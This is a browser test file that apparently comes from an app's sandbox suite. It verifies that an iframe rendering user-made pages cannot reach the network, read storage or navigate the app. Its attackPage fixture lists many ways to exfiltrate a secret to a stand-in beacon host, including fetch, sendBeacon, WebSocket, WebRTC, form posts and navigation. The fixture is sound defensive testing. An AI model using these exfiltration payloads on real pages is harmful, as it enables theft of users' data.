// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 Mycelium Contributors

/**
 * A view memory's page, in a real browser, under the frame's real rules: it
 * can't reach the network, can't read the app's storage and can't navigate the
 * app. The host page is served with the app's own page headers and frames the
 * page exactly as the app does; a second server on another origin counts every
 * request that reaches it, and any request at all is a failure.
 *
 * Runs under `vitest.frame.config.ts` (`npm run test:frame`), in the browsers
 * `VIEW_FRAME_BROWSERS` names (default chromium; the desktop app on a Mac is
 * WebKit).
 */

import http from "node:http";
import type { AddressInfo } from "node:net";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { chromium, firefox, webkit, type Browser, type BrowserType } from "playwright";
import { PAGE_SECURITY_HEADERS } from "./page-headers";
import { VIEW_SANDBOX, buildViewDocument, type ViewTheme } from "./view-page";

const THEME: ViewTheme = {
  mode: "light",
  colors: { bg: "#fff", text: "#111", accent: "#096a7b" },
  fonts: { sans: "system-ui", mono: "monospace" },
};

const SECRET = "app-secret-7f3a";

interface Served {
  url: string;
  hits: string[];
  close: () => Promise<void>;
}

function serve(handler: (req: http.IncomingMessage, res: http.ServerResponse) => void): Promise<Served> {
  const hits: string[] = [];
  const server = http.createServer((req, res) => {
    hits.push(`${req.method} ${req.url}`);
    handler(req, res);
  });
  return new Promise((resolve) => {
    server.listen(0, "127.0.0.1", () => {
      const { port } = server.address() as AddressInfo;
      resolve({
        url: `http://127.0.0.1:${port}`,
        hits,
        close: () => new Promise((done) => server.close(() => done())),
      });
    });
  });
}

/** Everything a hostile page might try, reported back over postMessage. */
function attackPage(beacon: string): string {
  const b = (path: string) => `${beacon}/${path}?d=${SECRET}`;
  return `
<img src="${b("img")}">
<link rel="stylesheet" href="${b("css")}">
<link rel="prefetch" href="${b("prefetch")}">
<link rel="preload" as="fetch" href="${b("preload")}">
<link rel="dns-prefetch" href="${beacon}">
<script src="${b("script")}"></script>
<style>@import url("${b("import")}"); body { background: url("${b("bg")}"); }
@font-face { font-family: x; src: url("${b("font")}"); } p { font-family: x; }</style>
<p>text</p>
<video src="${b("video")}"></video>
<object data="${b("object")}"></object>
<iframe src="${b("iframe")}"></iframe>
<form id="f" action="${b("form")}" method="post"><input name="d" value="${SECRET}"></form>
<a id="a" href="${b("anchor")}" target="_top">x</a>
<script>
(async () => {
  const out = {};
  const tryIt = async (name, fn) => {
    try { out[name] = String(await fn()); } catch (e) { out[name] = "blocked: " + (e && e.name); }
  };
  await tryIt("fetch", () => fetch(${JSON.stringify(b("fetch"))}).then((r) => r.status));
  await tryIt("xhr", () => new Promise((ok, no) => {
    const x = new XMLHttpRequest(); x.open("GET", ${JSON.stringify(b("xhr"))});
    x.onload = () => ok(x.status); x.onerror = () => no(new Error("xhr")); x.send();
  }));
  await tryIt("beacon", () => navigator.sendBeacon(${JSON.stringify(b("beacon"))}, "x"));
  await tryIt("websocket", () => new WebSocket(${JSON.stringify(beacon.replace("http", "ws") + "/ws")}));
  await tryIt("eventsource", () => new EventSource(${JSON.stringify(b("sse"))}));
  await tryIt("image", () => { const i = new Image(); i.src = ${JSON.stringify(b("image"))}; return "set"; });
  await tryIt("worker", () => new Worker(URL.createObjectURL(new Blob(["fetch('${b("worker")}')"]))));
  await tryIt("import", () => import(${JSON.stringify(b("module"))}));
  await tryIt("localStorage", () => localStorage.getItem("secret"));
  await tryIt("sessionStorage", () => sessionStorage.getItem("secret"));
  await tryIt("indexedDB", () => new Promise((ok, no) => { const r = indexedDB.open("x"); r.onsuccess = () => ok("open"); r.onerror = () => no(r.error); }));
  await tryIt("cookie", () => document.cookie);
  await tryIt("parentDocument", () => parent.document.title);
  await tryIt("parentStorage", () => parent.localStorage.getItem("secret"));
  await tryIt("form", () => { document.getElementById("f").submit(); return "submitted"; });
  await tryIt("open", () => window.open(${JSON.stringify(b("popup"))}));
  await tryIt("topLocation", () => { top.location.href = ${JSON.stringify(b("top"))}; return "set"; });
  await tryIt("anchorTop", () => { document.getElementById("a").click(); return "clicked"; });
  const rtc = (PC) => { const pc = new PC({ iceServers: [{ urls: "stun:example.invalid:3478" }] }); pc.createDataChannel("x"); return pc.createOffer().then((o) => pc.setLocalDescription(o)).then(() => "made"); };
  await tryIt("rtc", () => rtc(window.RTCPeerConnection));
  await tryIt("rtcWebkit", () => rtc(window.webkitRTCPeerConnection));
  await tryIt("rtcViaFrame", () => {
    const f = document.createElement("iframe");
    document.body.appendChild(f);
    return rtc(f.contentWindow.RTCPeerConnection);
  });
  await tryIt("rtcViaPrototype", () => rtc(RTCDataChannel.prototype.constructor));
  parent.postMessage({ type: "attack:done", out }, "*");
  // Last: navigate this frame itself, with the secret in the address.
  setTimeout(() => { location.href = ${JSON.stringify(b("self"))}; }, 50);
})();
</script>`;
}

function hostPage(srcdoc: string): string {
  const attr = srcdoc.replace(/&/g, "&amp;").replace(/"/g, "&quot;");
  return `<!doctype html><html><head><title>host</title></head><body>
<script>localStorage.setItem("secret", ${JSON.stringify(SECRET)}); document.cookie = "secret=${SECRET}";
window.results = new Promise((ok) => addEventListener("message", (e) => { if (e.data && e.data.type === "attack:done") ok(e.data.out); }));</script>
<iframe id="view" sandbox="${VIEW_SANDBOX}" srcdoc="${attr}"></iframe>
</body></html>`;
}

const BROWSERS: Record<string, BrowserType> = { chromium, webkit, firefox };
const names = (process.env.VIEW_FRAME_BROWSERS ?? "chromium").split(",").map((s) => s.trim()).filter(Boolean);

describe.each(names)("a view page in %s", (name) => {
  let browser: Browser;
  let beacon: Served;
  let host: Served;
  let out: Record<string, string>;
  let appUrl: string;
  let popups: string[];

  beforeAll(async () => {
    browser = await BROWSERS[name].launch();
    beacon = await serve((_req, res) => res.end("ok"));
    const doc = buildViewDocument({ html: attackPage(beacon.url.replace("127.0.0.1", "localhost")), uses: [] }, THEME, {});
    host = await serve((req, res) => {
      for (const { key, value } of PAGE_SECURITY_HEADERS) res.setHeader(key, value);
      res.setHeader("Content-Type", "text/html");
      res.end(req.url === "/" ? hostPage(doc) : "");
    });
    const context = await browser.newContext();
    const page = await context.newPage();
    popups = [];
    context.on("page", (p) => popups.push(p.url()));
    await page.goto(host.url + "/");
    out = (await page.evaluate("window.results")) as Record<string, string>;
    // Give the frame's own navigation, and anything queued, time to go out.
    await page.waitForTimeout(1500);
    appUrl = page.url();
    if (process.env.VIEW_FRAME_REPORT) console.log(name, out);
  }, 60_000);

  afterAll(async () => {
    await browser?.close();
    await beacon?.close();
    await host?.close();
  });

  it("can't make a network request", () => {
    // The page ran: each attempt was made and refused, not skipped.
    expect(out.fetch).toMatch(/^blocked/);
    expect(out.xhr).toMatch(/^blocked/);
    expect(beacon.hits, "requests that reached another origin").toEqual([]);
    expect(host.hits.filter((h) => h !== "GET /"), "requests back to the app's origin").toEqual([]);
    // WebRTC reaches a STUN or TURN server outside any CSP: it isn't there.
    for (const rtc of ["rtc", "rtcWebkit", "rtcViaFrame", "rtcViaPrototype"]) {
      expect(out[rtc], rtc).toMatch(/^blocked/);
    }
  });

  it("can't read the app's storage", () => {
    for (const read of ["localStorage", "sessionStorage", "indexedDB", "cookie", "parentDocument", "parentStorage"]) {
      expect(out[read], read).toMatch(/^blocked|^$/);
      expect(out[read], read).not.toContain(SECRET);
    }
  });

  it("can't navigate the app or open a window", () => {
    expect(out.topLocation).toMatch(/^blocked/);
    expect(appUrl, "the app stays where it was").toBe(host.url + "/");
    expect(popups, "no window opened").toEqual([]);
  });
});

/** A page that uses every library, each for something small, and reports. */
const EVERY_LIBRARY = `
<pre class="mermaid">flowchart LR
  a --> b</pre>
<div id="plot"></div><div id="vl"></div><div id="cy" style="width:200px;height:120px"></div>
<i data-lucide="check"></i><div id="tex"></div>
<pre><code class="language-python">def f(x): return x</code></pre>
<div id="app"></div><div id="tw" class="bg-accent">tw</div>
<script>
window.addEventListener("load", async () => {
  const out = {};
  const t = async (name, fn) => { try { out[name] = String(await fn()); } catch (e) { out[name] = "error: " + e.message; } };
  await t("plot", () => document.getElementById("plot").appendChild(Plot.barY([1, 2]).plot()).tagName);
  await t("d3", () => d3.sum([1, 2, 3]));
  await t("vega-lite", async () => {
    await vegaEmbed("#vl", { data: { values: [{ a: "x", b: 1 }] }, transform: [{ calculate: "datum.b * 2", as: "c" }],
      mark: "bar", encoding: { x: { field: "a" }, y: { field: "c", type: "quantitative" }, tooltip: { field: "c" } } });
    return document.querySelector("#vl svg") ? "svg" : "none";
  });
  await t("cytoscape", () => cytoscape({ container: document.getElementById("cy"), headless: false,
    elements: [{ data: { id: "a" } }, { data: { id: "b" } }, { data: { source: "a", target: "b" } }] }).nodes().length);
  await t("lucide", () => { lucide.createIcons(); return document.querySelector("svg.lucide") ? "svg" : "none"; });
  await t("katex", () => { katex.render("x^2", document.getElementById("tex")); return document.querySelector("#tex math") ? "math" : "none"; });
  await t("marked", () => marked.parse("# hi").trim());
  await t("prism", () => document.querySelector("code.language-python .token") ? "highlighted" : "none");
  await t("papaparse", () => Papa.parse("a,b\\n1,2", { header: true }).data[0].b);
  await t("date-fns", () => dateFns.format(new Date(2026, 0, 2), "yyyy-MM-dd"));
  await t("preact", () => { preact.render(preact.html\`<b id="p">ok</b>\`, document.getElementById("app")); return document.getElementById("p").textContent; });
  await new Promise((r) => setTimeout(r, 800));
  await t("mermaid", () => document.querySelector(".mermaid svg") ? "svg" : "none");
  await t("tailwind", () => getComputedStyle(document.getElementById("tw")).backgroundColor);
  parent.postMessage({ type: "attack:done", out, violations: window.__violations }, "*");
});
</script>`;

/** Every CSP refusal in the frame, from before any library runs. */
const RECORD_VIOLATIONS = `<script>window.__violations = [];
document.addEventListener("securitypolicyviolation", (e) => window.__violations.push(e.violatedDirective + " " + e.blockedURI));</script>`;

describe.each(names)("every library in %s", (name) => {
  let browser: Browser;
  let beacon: Served;
  let host: Served;
  let result: { out: Record<string, string>; violations: string[] };

  beforeAll(async () => {
    const { readFileSync } = await import("node:fs");
    const { fileURLToPath } = await import("node:url");
    const { urlOf } = await import("./view-assets");
    const { VIEW_LIBRARIES, assetsFor } = await import("./view-page");
    const uses = Object.keys(VIEW_LIBRARIES) as (keyof typeof VIEW_LIBRARIES)[];
    const assets = Object.fromEntries(assetsFor(uses).map((a) => [a, readFileSync(fileURLToPath(urlOf(a)), "utf8")]));
    const theme = { ...THEME, colors: { ...THEME.colors, accent: "rgb(9, 106, 123)" } };
    const doc = buildViewDocument({ html: EVERY_LIBRARY, uses }, theme, assets).replace(
      /(<meta http-equiv="Content-Security-Policy"[^>]*>)/,
      `$1${RECORD_VIOLATIONS}`,
    );
    browser = await BROWSERS[name].launch();
    beacon = await serve((_req, res) => res.end("ok"));
    host = await serve((req, res) => {
      for (const { key, value } of PAGE_SECURITY_HEADERS) res.setHeader(key, value);
      res.setHeader("Content-Type", "text/html");
      res.end(
        req.url === "/"
          ? `<!doctype html><script>window.results = new Promise((ok) => addEventListener("message", (e) => { if (e.data && e.data.type === "attack:done") ok(e.data); }));</script>
<iframe sandbox="${VIEW_SANDBOX}" style="width:800px;height:900px" srcdoc="${doc.replace(/&/g, "&amp;").replace(/"/g, "&quot;")}"></iframe>`
          : "",
      );
    });
    const page = await browser.newPage();
    await page.goto(host.url + "/");
    result = (await page.evaluate("window.results")) as typeof result;
    await page.waitForTimeout(500);
    if (process.env.VIEW_FRAME_REPORT) console.log(name, result);
  }, 120_000);

  afterAll(async () => {
    await browser?.close();
    await beacon?.close();
    await host?.close();
  });

  it("each one works inside the frame", () => {
    expect(result.out).toEqual({
      plot: "svg",
      d3: "6",
      "vega-lite": "svg",
      cytoscape: "2",
      lucide: "svg",
      katex: "math",
      marked: "<h1>hi</h1>",
      prism: "highlighted",
      papaparse: "2",
      "date-fns": "2026-01-02",
      preact: "ok",
      mermaid: "svg",
      tailwind: "rgb(9, 106, 123)",
    });
  });

  it("none of them asks for anything the frame refuses, or reaches the network", () => {
    expect(result.violations).toEqual([]);
    expect(host.hits.filter((h) => h !== "GET /")).toEqual([]);
    expect(beacon.hits).toEqual([]);
  });
});
